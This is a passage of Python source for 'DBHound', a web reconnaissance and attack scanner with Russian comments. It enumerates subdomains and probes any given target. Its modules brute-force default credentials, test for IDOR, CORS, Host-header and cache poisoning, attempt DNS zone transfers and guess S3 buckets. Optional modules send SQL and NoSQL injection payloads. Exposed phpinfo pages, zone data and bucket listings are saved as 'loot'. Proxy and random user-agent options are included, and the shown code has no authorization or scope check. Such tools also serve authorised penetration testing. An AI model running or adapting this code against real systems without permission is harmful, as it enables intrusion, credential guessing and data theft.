        r2, _ = self.eng.req("GET", jn(base, "readme.html"))
        if r2 is not None and r2.status_code == 200:
            m = re.search(r"Version\s+([\d.]+)", btext(r2))
            self.rep.add("LOW", "wp-version", jn(base, "readme.html"),
                         m.group(1) if m else 'version exposed in readme', confidence="confirmed")

    def m_phpinfo(self, base):
        for p in ("phpinfo.php", "info.php", "test.php", "php_info.php", "i.php", "_info.php"):
            u = jn(base, p)
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200:
                continue
            if "php_version" in btext(r) or "PHP Version" in btext(r):
                self.rep.add("HIGH", "phpinfo", u, 'phpinfo is exposed', confidence="confirmed")
                self.loot.save(u, r.content, "text/html", "phpinfo")
                for m in re.finditer(r"DOCUMENT_ROOT[^<]*</td><td[^>]*>([^<]+)", btext(r)):
                    self.rep.add("MED", "docroot", u, m.group(1).strip()[:120],
                                 confidence="confirmed")

    def m_default_creds(self, base):
        pairs = [("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
                 ("root", "root"), ("admin", "123456"), ("test", "test")]
        for u in list(dict.fromkeys(self.found.get(base, [])))[:12]:
            r0, _ = self.eng.req("GET", u)
            if r0 is None or r0.status_code not in (401, 403):
                continue
            for usr, pwd in pairs:
                r, _ = self.eng.req("GET", u, auth=(usr, pwd))
                if r is not None and r.status_code == 200 and len(r.content or b"") > 200:
                    self.rep.add("HIGH", "default-creds", u, f"{usr}:{pwd}",
                                 f"curl -sk -u {usr}:{pwd} '{u}'", "confirmed")
                    break

    def m_idor(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:40]:
            segs = [s for s in urlparse(u).path.split("/") if s.isdigit() and len(s) <= 7]
            if not segs:
                continue
            num = int(segs[-1])
            r0, _ = self.eng.req("GET", u)
            if r0 is None or r0.status_code != 200:
                continue
            b = len(r0.content or b"")
            for delta in (1, -1, 2):
                n = num + delta
                if n < 1:
                    continue
                alt = u.replace(f"/{num}", f"/{n}", 1)
                r, _ = self.eng.req("GET", alt)
                if r is not None and r.status_code == 200 and \
                        abs(len(r.content or b"") - b) > 80:
                    self.rep.add("LOW", "idor", alt, f"adjacent ID {n} returns different content",
                                 confidence="likely")
                    break

    def m_cors(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:20]:
            org = "https://dhz" + rnd(4) + ".example.com"
            r, _ = self.eng.req("GET", u, headers={"Origin": org})
            if r is None:
                continue
            acao = r.headers.get("Access-Control-Allow-Origin", "")
            acac = r.headers.get("Access-Control-Allow-Credentials", "").lower()
            if not acao:
                continue
            if acao == "*":
                self.rep.add("LOW", "cors-wildcard", u, "ACAO: *", confidence="confirmed")
            elif acao == org:
                sev = "HIGH" if acac == "true" else "MED"
                self.rep.add(sev, "cors-reflect", u,
                             f"Origin reflected, credentials={acac or 'no'}",
                             f"curl -sk -H 'Origin: {org}' '{u}'", "confirmed")
            if acac == "true" and acao == "*":
                self.rep.add("MED", "cors-star-creds", u, 'ACAO:* combined with credentials',
                             confidence="confirmed")

    def m_hostheader(self, base):
        evil = "dhz" + rnd(6) + ".example.com"
        r0, _ = self.eng.req("GET", base)
        if r0 is None:
            return
        t0 = btext(r0)
        for hdrs, label in (({"Host": evil}, "Host"),
                            ({"X-Forwarded-Host": evil}, "X-Forwarded-Host"),
                            ({"X-Forwarded-Host": evil, "X-Forwarded-Server": evil},
                             "X-Forwarded-Host+Server")):
            r, _ = self.eng.req("GET", base, headers=hdrs)
            if r is None:
                continue
            if evil in btext(r) and evil not in t0:
                self.rep.add("MED", "host-header", base, f"{label} is reflected in the response body",
                             f"curl -sk -H '{list(hdrs)[0]}: {evil}' '{base}'", "confirmed")

    def m_ratelimit(self, base):
        u = jn(base, "/" + rnd(8))
        codes = []
        for _ in range(6):
            r, _ = self.eng.req("GET", u, retries=0)
            codes.append(r.status_code if r is not None else 0)
        if 429 in codes or 503 in codes:
            self.rep.add("INFO", "ratelimit-detected", base, f"status codes: {codes}",
                         confidence="confirmed")
        else:
            self.rep.add("INFO", "ratelimit-none", base, f"status codes: {codes}", confidence="confirmed")

    def m_cache(self, base):
        u = jn(base, "/" + rnd(10))
        r1, _ = self.eng.req("GET", u, headers={"X-Forwarded-Host": "dhz-cache-test.tld"})
        if r1 is None:
            return
        r2, _ = self.eng.req("GET", u, headers={"X-Forwarded-Host": "dhz-cache-test.tld"})
        if r2 is None:
            return
        if "dhz-cache-test" in btext(r1) and "dhz-cache-test" not in btext(r2):
            self.rep.add("LOW", "cache-poison", u, 'X-Forwarded-Host was not reflected on a second request',
                         confidence="likely")
        for h in ("X-Cache", "CF-Cache-Status", "Age", "X-Varnish"):
            if h in r1.headers:
                self.rep.add("INFO", "cache-header", base, f"{h}: {r1.headers[h][:40]}",
                             confidence="confirmed")

    # ── 15. DNS / takeover / бакеты ──
    def m_dns(self, base):
        host = urlparse(base).netloc.split(":")[0]
        for t in resolve_all(host, 16):
            if t.startswith("v=spf1"):
                self.rep.add("INFO", "dns-spf", host, t[:200], confidence="confirmed")
        dmarc = resolve_all("_dmarc." + host, 16)
        if dmarc:
            self.rep.add("INFO", "dns-dmarc", host, dmarc[0][:200], confidence="confirmed")
        else:
            self.rep.add("LOW", "dns-no-dmarc", host, 'DMARC is not configured', confidence="confirmed")
        chain = cname_chain(host)
        if chain:
            self.rep.add("INFO", "dns-cname", host, " -> ".join(chain)[:200],
                         confidence="confirmed")
            last = chain[-1].lower()
            for suffix, marks in TAKEOVER_SIGNS:
                if not last.endswith(suffix):
                    continue
                r, _ = self.eng.req("GET", base)
                body = btext(r).lower() if r is not None else ""
                if any(m.lower() in body for m in marks):
                    self.rep.add("HIGH", "takeover", host, f"CNAME points to {last} without application",
                                 confidence="confirmed")
                break
        for ns in resolve_all(host, 2)[:2]:
            recs = axfr(host, ns)
            if len(recs) > 5:
                self.rep.add("HIGH", "axfr", host, f"zone transferred via {ns}, records {len(recs)}",
                             confidence="confirmed")
                self.loot.save(base, json.dumps(recs[:500]).encode(), "application/json", "axfr")
                break

    def m_buckets(self, base):
        host = urlparse(base).netloc.split(":")[0]
        stem = host.split(".")[0]
        cands = {stem, stem + "-backup", stem + "-backups", stem + "-dev", stem + "-static",
                 stem + "-assets", stem + "-media", stem + "-files", stem + "-uploads",
                 stem + "-data", host.replace(".", "-")}
        for name in list(cands)[:12]:
            u = f"https://{name}.s3.amazonaws.com/"
            r, _ = self.eng.req("GET", u)
            if r is None:
                continue
            txt = btext(r)
            if r.status_code == 200 and "ListBucketResult" in txt:
                self.rep.add("HIGH", "s3-bucket", u, 'Bucket listing is enabled', confidence="confirmed")
                self.loot.save(u, r.content, "application/xml", "bucket")
            elif r.status_code == 403 and "AccessDenied" in txt:
                self.rep.add("MED", "s3-bucket-exists", u, 'Bucket exists; listing is disabled',
                             confidence="confirmed")

    # ── 16. подмешивание найденных путей ──
    def _consume_new(self, base):
        extra = self.new_paths.get(base, set())
        if not extra:
            return
        norm = set()
        for e in extra:
            if e.startswith(("GET ", "POST ", "PUT ", "DELETE ")):
                continue
            norm.add(e.lstrip("/"))
        norm = {n for n in norm if 0 < len(n) < 120}
        if norm:
            self.rep.add("INFO", "expand", base, f"checking discovered resources: {len(norm)}",
                         confidence="confirmed")
            self.scan_list(base, norm, "expanded", "LOW")

    # ── оркестратор ──
    def run_host(self, base):
        if not self.m_probe(base):
            return
        for name, fn, need in ORDER:
            if need > self.cfg.depth:
                continue
            if self.cfg.only and name not in self.cfg.only:
                continue
            if name in self.cfg.skip:
                continue
            if name == "bypass403" and self.cfg.skip403:
                continue
            if self.eng.budget.stopped:
                return
            try:
                getattr(self, fn)(base)
            except Exception as e:
                self.rep.add("INFO", "module-err", base, f"{name}: {e}", confidence="confirmed")
        if self.cfg.legacy_inj and self.cfg.depth >= 3:
            for fn in (self.m_sqli, self.m_nosql):
                try:
                    fn(base)
                except Exception:
                    pass

    # ── совместимость ──
    def m_sqli(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:30]:
            for p in [k for k, _ in parse_qsl(urlparse(u).query)][:3]:
                r0, _ = self.eng.req("GET", u)
                if r0 is None:
                    continue
                bt = btext(r0)
                for pl in SQLI_ERR:
                    r, _ = self.eng.req("GET", build_url(u, p, pl))
                    if r is None:
                        continue
                    m = DB_ERROR_RE.search(btext(r))
                    if m and m.group(0) not in bt:
                        self.rep.add("CRIT", "sqli-error", build_url(u, p, pl),
                                     f"'{p}' → {m.group(0)}", confidence="confirmed")
                        break
                for pl, need in SQLI_TIME:
                    r, el = self.eng.req("GET", build_url(u, p, pl),
                                         timeout=max(self.cfg.timeout, need + 8))
                    if r is not None and el >= need * 0.85:
                        self.rep.add("CRIT", "sqli-time", build_url(u, p, pl),
                                     f"'{p}': {el:.1f}s", confidence="confirmed")
                        break

    def m_nosql(self, base):
        for u in list(dict.fromkeys(self.found.get(base, [])))[:60]:
            r0, _ = self.eng.req("GET", u, headers={"Accept": "application/json"})
            if r0 is None:
                continue
            b = len(r0.content or b"")
            for pl in NOSQL:
                r, _ = self.eng.req("POST", u, body=pl,
                                    headers={"Content-Type": "application/json"})
                if r is None or r.status_code != 200:
                    continue
                if len(r.content or b"") > max(200, b * 1.4):
                    self.rep.add("MED", "nosql", u, pl, confidence="likely")
                    break

# ══════════════════════════════ ПОДДОМЕНЫ ══════════════════════════════

def passive_subs(root, cfg, rep):
    out = set()
    srcs = [
        ("crt.sh", f"https://crt.sh/?q=%25.{root}&output=json",
         lambda t: {n.strip().lstrip("*.").lower() for m in json.loads(t)
                    for n in (m.get("name_value") or "").split("\\n") if n.strip()}),
        ("certspotter", f"https://api.certspotter.com/v1/issuances?domain={root}&include_subdomains=true&expand=dns_names",
         lambda t: {n.lstrip("*.").lower() for m in json.loads(t) for n in m.get("dns_names", [])}),
        ("hackertarget", f"https://api.hackertarget.com/hostsearch/?q={root}",
         lambda t: {l.split(",")[0].lower() for l in t.splitlines() if "," in l}),
        ("otx", f"https://otx.alienvault.com/api/v1/indicators/domain/{root}/passive_dns",
         lambda t: {h["hostname"].lower() for h in json.loads(t).get("passive_dns", [])}),
        ("rapiddns", f"https://rapiddns.io/subdomain/{root}?full=1",
         lambda t: {m.lower() for m in re.findall(
             r"<td>([\w.-]+\." + re.escape(root) + r")</td>", t)}),
        ("urlscan", f"https://urlscan.io/api/v1/search/?q=domain:{root}",
         lambda t: {h["page"]["domain"].lower() for h in json.loads(t).get("results", [])
                    if h.get("page", {}).get("domain")}),
    ]

    def one(item):
        name, url, parse = item
        try:
            r = requests.get(url, timeout=25, headers={"User-Agent": UA_POOL[0]},
                             proxies=cfg.proxies or None, verify=False)
            return name, (parse(r.text) if r.status_code == 200 else set())
        except Exception:
            return name, set()

    with ThreadPoolExecutor(max_workers=6) as ex:
        for name, got in ex.map(one, srcs):
            got = {g for g in got if g.endswith("." + root) or g == root}
            if got:
                rep.add("INFO", "subs-src", f"https://{root}", f"{name}: +{len(got)}",
                        confidence="confirmed")
                out |= got
    return out


def enum_hosts(cfg, eng, rep):
    root = cfg.root
    cands = {root}
    if cfg.passive:
        cands |= passive_subs(root, cfg, rep)
    words = list(SUBS)
    if cfg.subs_wordlist:
        try:
            with open(cfg.subs_wordlist, encoding="utf-8", errors="ignore") as f:
                words += [l.strip() for l in f if l.strip() and not l.startswith("#")]
        except OSError as e:
            print(f"{C['HIGH']}[!] {e}{C['R']}")
    cands |= {f"{w}.{root}" for w in words}

    inc = re.compile(cfg.include_re, re.I) if cfg.include_re else None
    exc = re.compile(cfg.exclude_re, re.I) if cfg.exclude_re else None
    cands = {c for c in cands if (not inc or inc.search(c)) and (not exc or not exc.search(c))}

    wild = set()
    for _ in range(3):
        wild |= set(resolve_all(rnd(12) + "." + root, 1))

    resolved = {}
    with ThreadPoolExecutor(max_workers=60) as ex:
        futs = {ex.submit(resolve_all, c, 1): c for c in cands}
        for f in as_completed(futs):
            c, ips = futs[f], f.result()
            if not ips:
                continue
            if wild and set(ips) <= wild and c != root:
                continue
            resolved[c] = ips
    print(f"{C['OK']}[*] Resolved: {len(resolved)} of {len(cands)}{C['R']}")
    return sorted(resolved, key=lambda x: -sum(s for k, s in PRIO if k in x))


def probe_hosts(cfg, eng, hosts):
    def one(h):
        for scheme in ((cfg.scheme,) if getattr(cfg, "scheme", None) else ("https", "http")):
            u = f"{scheme}://{h}"
            r, _ = eng.req("GET", u, timeout=cfg.timeout, retries=0)
            if r is not None:
                return u
        return None
    out = []
    with ThreadPoolExecutor(max_workers=min(cfg.conc, 40)) as ex:
        for u in ex.map(one, hosts):
            if u:
                out.append(u)
    return out

# ══════════════════════════════ УТИЛИТЫ ══════════════════════════════

def btext(r):
    try:
        return r.text or ""
    except Exception:
        return ""


def rnd(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def jn(base, p):
    return base.rstrip("/") + "/" + p.lstrip("/")


def build_url(url, param, val):
    p = urlsplit(url)
    pairs = [(k, v) for k, v in parse_qsl(p.query, keep_blank_values=True) if k != param]
    pairs.append((param, val))
    q = "&".join(f"{quote(str(k), safe='')}={quote(str(v), safe='')}" for k, v in pairs)
    return urlunsplit((p.scheme, p.netloc, p.path, q, ""))


def norm_root(t):
    if not t.startswith(("http://", "https://")):
        t = "https://" + t
    p = urlsplit(t)
    return p.scheme, p.netloc

# ══════════════════════════════ ЗАПУСК ══════════════════════════════

def run_scan(cfg, quiet=False, subs_only=False):
    rep = Reporter(quiet, cfg.known, cfg.logfile)
    if not cfg.outdir:
        cfg.outdir = os.path.join(BASE_DIR, "loot")
    eng = Engine(cfg, rep)
    loot = Loot(cfg, rep, eng)
    t0 = time.time()

    print(f"{C['T']}┌─ target: {cfg.root}{C['R']}")
    print(f"{C['T']}│  RPS/host: {cfg.host_rps}  global RPS: {cfg.global_rps}  "
          f"threads: {cfg.host_conc}/{cfg.conc}  depth: {cfg.depth}  "
          f"adaptive: {'yes' if cfg.adaptive else 'no'}{C['R']}")
    if cfg.only:
        print(f"{C['T']}│  only: {', '.join(sorted(cfg.only))}{C['R']}")
    if cfg.skip:
        print(f"{C['T']}│  skip: {', '.join(sorted(cfg.skip))}{C['R']}")
    print(f"{C['T']}└─ output: {loot.dir}{C['R']}\n")

    if cfg.subs:
        hosts = enum_hosts(cfg, eng, rep)
        if not hosts:
            print(f"{C['W']}[!] DNS returned no names; trying the target directly{C['R']}")
            hosts = [cfg.root]
        hosts = [cfg.root] + [h for h in hosts[:cfg.max_hosts] if h != cfg.root]
        alive = probe_hosts(cfg, eng, hosts)
    else:
        alive = probe_hosts(cfg, eng, [cfg.root])

    if not alive:
        print(f"{C['HIGH']}[!] The target did not respond using the configured protocol{C['R']}")
        print(f"{C['DIM']}    Check system DNS, proxy settings and the configured port.{C['R']}")
        return

    print(f"{C['OK']}[*] Responding hosts: {len(alive)}{C['R']}\n")
    if subs_only:
        for u in alive:
            print(u)
        return

    scan = Scan(cfg, eng, rep, loot)
    try:
        with ThreadPoolExecutor(max_workers=max(1, cfg.conc // 2)) as ex:
            list(ex.map(scan.run_host, alive))
    finally:
        sev = {}
        for i in rep.items:
            sev[i["severity"]] = sev.get(i["severity"], 0) + 1
        new = sum(1 for i in rep.items if i["new"])
        print(f"\n{C['OK']}── Summary ──{C['R']}")
        print(f"  hosts: {len(alive)}  requests: {eng.budget.used}  "
              f"elapsed: {time.time() - t0:.0f}s")
        print(f"  findings: {len(rep.items)}"
              + (f" (new: {C['W']}{new}{C['R']})" if cfg.known else "")
              + f"  downloaded: {loot.saved} / {loot.bytes} bytes")
        for s in ("CRIT", "HIGH", "MED", "LOW", "INFO"):
            if s in sev:
                print(f"  {C.get(s)}{s}{C['R']}: {sev[s]}")
        print(f"\n{C['DIM']}  per-host rate:{C['R']}")
        for st in eng.stats():
            print(f"    {st['host']:38} req={st['req']:<5} thr={st['throttle']:<3} "
                  f"rps={st['rps']:<5} {'ok' if st['open'] else 'OFF'}")
        stamp = int(time.time())
        out = os.path.join(loot.dir, f"report-{stamp}.json")
        rep.dump_json(out)
        print(f"{C['OK']}[+] Report: {out}{C['R']}")
        if cfg.html:
            hp = os.path.join(loot.dir, f"report-{stamp}.html")
            rep.dump_html(hp, cfg.root)
            print(f"{C['OK']}[+] HTML: {hp}{C['R']}")
        print(f"{C['OK']}[+] Manifest: {loot.manifest}{C['R']}")
        if cfg.state_file:
            try:
                with open(cfg.state_file, "w", encoding="utf-8") as f:
                    json.dump({"seen": sorted(cfg.seen)}, f)
                print(f"{C['OK']}[+] State: {cfg.state_file}{C['R']}")
            except OSError:
                pass

# ══════════════════════════════ МЕНЮ ══════════════════════════════

DEFAULT_MENU = {"target": "", "preset": "2", "subs": True, "download": True, "outdir": "",
                "cookie": "", "header": "", "proxy": "", "exclude": "", "max_hosts": 250,
                "max_file": 25, "adaptive": True, "budget": 0, "minutes": 0, "depth": 2,
                "only": "", "skip": "", "git": 250}


def load_menu():
    try:
        with open(INI, encoding="utf-8") as f:
            d = json.load(f)
        for k in DEFAULT_MENU:
            d.setdefault(k, DEFAULT_MENU[k])
        return d
    except Exception:
        return dict(DEFAULT_MENU)


def save_menu(m):
    try:
        with open(INI, "w", encoding="utf-8") as f:
            json.dump(m, f, ensure_ascii=False, indent=2)
    except OSError:
        pass


def ask(prompt, default=""):
    v = input(f"{C['T']}{prompt}{C['R']}" + (f" [{default}]" if default != "" else "") + ": ").strip()
    return v if v else default


def banner():
    print(f"""{C['T']}
  ██████╗ ██████╗ ██╗  ██╗ ██████╗ ██╗   ██╗███╗   ██╗██████╗
  ██╔══██╗██╔══██╗██║  ██║██╔═══██╗██║   ██║████╗  ██║██╔══██╗
  ██║  ██║██████╔╝███████║██║   ██║██║   ██║██╔██╗ ██║██║  ██║
  ██║  ██║██╔══██╗██╔══██║██║   ██║██║   ██║██║╚██╗██║██║  ██║
  ██████╔╝██████╔╝██║  ██║╚██████╔╝╚██████╔╝██║ ╚████║██████╔╝
  ╚═════╝ ╚═════╝ ╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝╚═════╝   v5.0
{C['R']}{C['DIM']}  52 modules · adaptive rate limiting · .git recovery · null-byte tests · DB injection tests{C['R']}
""")


def menu_loop():
    m = load_menu()
    banner()
    while True:
        pr = PRESETS.get(m["preset"], PRESETS["2"])
        print(f"{C['DIM']}───────────────────────────────────────────────────────────{C['R']}")
        print(f"  target   : {C['OK']}{m['target'] or '— not set —'}{C['R']}")
        print(f"  preset   : {C['OK']}{m['preset']}) {pr[0]}{C['R']}  depth: {m['depth']}")
        print(f"  subdomains: {C['OK']}{'yes' if m['subs'] else 'no'}{C['R']}  "
              f"downloads: {C['OK']}{'yes' if m['download'] else 'no'}{C['R']}  "
              f"adaptive: {C['OK']}{'yes' if m['adaptive'] else 'no'}{C['R']}  "
              f"hosts: {m['max_hosts']}")
        print(f"  output   : {m['outdir'] or os.path.join(BASE_DIR, 'loot')}")
        print(f"  budgets  : requests {m['budget'] or '∞'}  minutes {m['minutes'] or '∞'}  "
              f"file {m['max_file']}MiB  Git objects {m['git']}")
        print(f"  only: {m['only'] or '—'}   skip: {m['skip'] or '—'}")
        print(f"  cookies: {'present' if m['cookie'] else '—'}  headers: {'present' if m['header'] else '—'}  "
              f"proxy: {m['proxy'] or '—'}  exclude: {m['exclude'] or '—'}")
        print(f"{C['DIM']}───────────────────────────────────────────────────────────{C['R']}")
        print('  1) Target            2) Speed preset (1-4)')
        print('  3) Subdomains        4) Downloads')
        print('  5) Output folder     6) Host limit')
        print('  7) Cookies / headers / proxy / filter')
        print('  8) Request budget    9) Time budget      a) Toggle adaptive mode')
        print('  d) Depth             f) Include modules  g) Exclude modules')
        print(f"  {C['OK']}s) START{C['R']}              {C['OK']}m) Host map only{C['R']}")
        print('  0) Exit')
        ch = ask('choice').lower()

        if ch and ch in ("s", "ы", "start", "старт", "m", "ь", "map", "карта"):
            ch = {"ы": "s", "start": "s", "старт": "s", "ь": "m",
                  "map": "m", "карта": "m"}.get(ch, ch)
        elif ch and ch not in [str(i) for i in range(10)] + ["a", "ф", "0", "d", "в", "f", "а",
                                                             "g", "п"]:
            if "." in ch or "/" in ch or "://" in ch:
                m["target"] = ch
                print(f"{C['OK']}  Target updated{C['R']}")
                continue

        if ch == "0":
            save_menu(m)
            return
        elif ch == "1":
            t = ask('URL or domain')
            if t:
                m["target"] = t
        elif ch == "2":
            for k, (d, _) in PRESETS.items():
                print(f"    {k}) {d}")
            p = ask('preset', m["preset"])
            if p in PRESETS:
                m["preset"] = p
                m["depth"] = PRESETS[p][1]["depth"]
        elif ch == "3":
            m["subs"] = not m["subs"]
        elif ch == "4":
            m["download"] = not m["download"]
        elif ch == "5":
            m["outdir"] = ask('folder', m["outdir"])
        elif ch == "6":
            v = ask('maximum hosts', str(m["max_hosts"]))
            if v.isdigit():
                m["max_hosts"] = int(v)
        elif ch == "7":
            m["cookie"] = ask("Cookie", m["cookie"])
            m["header"] = ask("Header 'K: V'", m["header"])
            m["proxy"] = ask('Proxy', m["proxy"])
            m["exclude"] = ask('Exclude hosts (regex)', m["exclude"])
        elif ch == "8":
            v = ask('request budget (0 = unlimited)', str(m["budget"]))
            if v.isdigit():
                m["budget"] = int(v)
        elif ch == "9":
            v = ask('time budget in minutes (0 = unlimited)', str(m["minutes"]))
            if v.isdigit():
                m["minutes"] = int(v)
        elif ch in ("a", "ф"):
            m["adaptive"] = not m["adaptive"]
        elif ch in ("d", "в"):
            v = ask('depth 1-3', str(m["depth"]))
            if v in ("1", "2", "3"):
                m["depth"] = int(v)
        elif ch in ("f", "а"):
            print('  modules: ' + ", ".join(MODULE_NAMES))
            m["only"] = ask('include modules (comma-separated; empty = all)', m["only"])
        elif ch in ("g", "п"):
            m["skip"] = ask('exclude modules (comma-separated)', m["skip"])
        elif ch in ("s", "m"):
            if not m["target"]:
                print(f"{C['HIGH']}  Set a target first{C['R']}")
                continue
            save_menu(m)
            cfg = Cfg()
            cfg.scheme, cfg.root = norm_root(m["target"])
            p = PRESETS.get(m["preset"], PRESETS["2"])[1]
            cfg.host_rps, cfg.host_conc = p["host_rps"], p["host_conc"]
            cfg.global_rps, cfg.conc = p["global_rps"], p["conc"]
            cfg.depth = m["depth"]
            cfg.subs, cfg.download, cfg.adaptive = m["subs"], m["download"], m["adaptive"]
            cfg.outdir, cfg.exclude_re = m["outdir"], m["exclude"]
            cfg.max_hosts, cfg.max_file = m["max_hosts"], m["max_file"] * 1024 * 1024
            cfg.git_objects = m["git"]
            cfg.only = {x.strip() for x in m["only"].split(",") if x.strip()}
            cfg.skip = {x.strip() for x in m["skip"].split(",") if x.strip()}
            cfg.budget = Budget(m["budget"] or None, m["minutes"] * 60)
            if m["cookie"]:
                cfg.headers["Cookie"] = m["cookie"]
            if m["header"] and ":" in m["header"]:
                k, v = m["header"].split(":", 1)
                cfg.headers[k.strip()] = v.strip()
            if m["proxy"]:
                cfg.proxies = {"http": m["proxy"], "https": m["proxy"]}
            cfg.ua = random.choice(UA_POOL)
            try:
                run_scan(cfg, subs_only=(ch == "m"))
            except KeyboardInterrupt:
                print(f"\n{C['HIGH']}[!] Interrupted{C['R']}")
            input(f"\n{C['DIM']}Enter — return to menu{C['R']}")
        else:
            print('  Unknown option')

# ══════════════════════════════ CLI ══════════════════════════════

def main():
    if len(sys.argv) == 1:
        try:
            menu_loop()
        except KeyboardInterrupt:
            print()
        return

    ap = argparse.ArgumentParser(description='DBHound — reconnaissance with adaptive rate limiting')
    ap.add_argument("target")
    ap.add_argument("--host-rps", type=float, default=4.0, help='requests per second per host')
    ap.add_argument("--global-rps", type=float, default=15.0, help='global RPS')
    ap.add_argument("--host-conc", type=int, default=3, help='concurrent requests per host')
    ap.add_argument("--conc", type=int, default=12, help='global concurrency')
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--retries", type=int, default=2)
    ap.add_argument("--depth", type=int, default=2, choices=(1, 2, 3))
    ap.add_argument("--no-adaptive", action="store_true")
    ap.add_argument("--jitter", type=float, default=0.25)
    ap.add_argument("--max-reqs", type=int, default=None)
    ap.add_argument("--max-minutes", type=float, default=0)
    ap.add_argument("--max-hosts", type=int, default=250)
    ap.add_argument("--max-file", type=int, default=25, help='MiB')
    ap.add_argument("--no-subs", action="store_true")
    ap.add_argument("--subs-only", action="store_true")
    ap.add_argument("--no-passive", action="store_true")
    ap.add_argument("--no-download", action="store_true")
    ap.add_argument("--download-all", action="store_true")
    ap.add_argument("--skip-403", action="store_true")
    ap.add_argument("--only", default="", help='run only these modules, comma-separated')
    ap.add_argument("--skip", default="", help='skip these modules, comma-separated')
    ap.add_argument("--list-modules", action="store_true")
    ap.add_argument("--legacy-inj", action="store_true", help='also run legacy m_sqli/m_nosql modules')
    ap.add_argument("--no-inj", action="store_true", help='disable null-byte and DB injection tests')
    ap.add_argument("--git-objects", type=int, default=250, help='object limit for .git recovery')
    ap.add_argument("--baseline", default="", help='previous report-*.json for comparison')
    ap.add_argument("--state", dest="state_file", default="", help='state file (seen)')
    ap.add_argument("--no-html", action="store_true")
    ap.add_argument("--log", dest="logfile", default="")
    ap.add_argument("--no-color", action="store_true")
    ap.add_argument("-w", "--wordlist", default="")
    ap.add_argument("--subs-wordlist", default="")
    ap.add_argument("--include", dest="include_re", default="")
    ap.add_argument("--exclude", dest="exclude_re", default="")
    ap.add_argument("-O", "--outdir", default="")
    ap.add_argument("-c", "--cookie", default="")
    ap.add_argument("-H", "--header", action="append", default=[])
    ap.add_argument("-A", "--user-agent", default="")
    ap.add_argument("--proxy", default="")
    ap.add_argument("--follow", action="store_true")
    ap.add_argument("--verify", action="store_true")
    ap.add_argument("-q", "--quiet", action="store_true")
    a = ap.parse_args()

    if a.no_color:
        no_color()
    if a.list_modules:
        for n, _, d in ORDER:
            print(f"{d}  {n}")
        return

    cfg = Cfg()
    cfg.scheme, cfg.root = norm_root(a.target)
    cfg.host_rps, cfg.global_rps = a.host_rps, a.global_rps
    cfg.host_conc, cfg.conc = a.host_conc, a.conc
    cfg.timeout, cfg.retries, cfg.depth = a.timeout, a.retries, a.depth
    cfg.adaptive, cfg.jitter = not a.no_adaptive, a.jitter
    cfg.subs, cfg.passive = not a.no_subs, not a.no_passive
    cfg.download, cfg.download_all = not a.no_download, a.download_all
    cfg.skip403 = a.skip_403
    cfg.max_hosts, cfg.max_file = a.max_hosts, a.max_file * 1024 * 1024
    cfg.git_objects = a.git_objects
    cfg.wordlist, cfg.subs_wordlist = a.wordlist, a.subs_wordlist
    cfg.include_re, cfg.exclude_re, cfg.outdir = a.include_re, a.exclude_re, a.outdir
    cfg.follow, cfg.insecure = a.follow, not a.verify
    cfg.ua = a.user_agent or random.choice(UA_POOL)
    cfg.legacy_inj, cfg.no_inj = a.legacy_inj, a.no_inj
    cfg.baseline, cfg.state_file, cfg.html, cfg.logfile = (a.baseline, a.state_file,
                                                           not a.no_html, a.logfile)
    cfg.budget = Budget(a.max_reqs, a.max_minutes * 60)
    cfg.only = {x.strip() for x in a.only.split(",") if x.strip()}
    cfg.skip = {x.strip() for x in a.skip.split(",") if x.strip()}
    if cfg.no_inj:
        cfg.skip |= {"nullbyte", "dbinj", "lfi"}
    if a.baseline:
        try:
            with open(a.baseline, encoding="utf-8") as f:
                cfg.known = {(i["kind"], i["url"]) for i in json.load(f)}
        except Exception:
            cfg.known = set()
    if a.state_file and os.path.exists(a.state_file):
        try:
            with open(a.state_file, encoding="utf-8") as f:
                cfg.seen |= {(m, u) for m, u in json.load(f).get("seen", [])}
        except Exception:
            pass
    if a.cookie:
        cfg.headers["Cookie"] = a.cookie
    for h in a.header:
        if ":" in h:
            k, v = h.split(":", 1)
            cfg.headers[k.strip()] = v.strip()
    if a.proxy:
        cfg.proxies = {"http": a.proxy, "https": a.proxy}

    def _stop(*_):
        cfg.budget.stopped = True
        print(f"\n{C['W']}[!] Stopping; finishing the report{C['R']}")
    signal.signal(signal.SIGINT, _stop)

    run_scan(cfg, quiet=a.quiet, subs_only=a.subs_only)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C['HIGH']}[!] Interrupted{C['R']}")
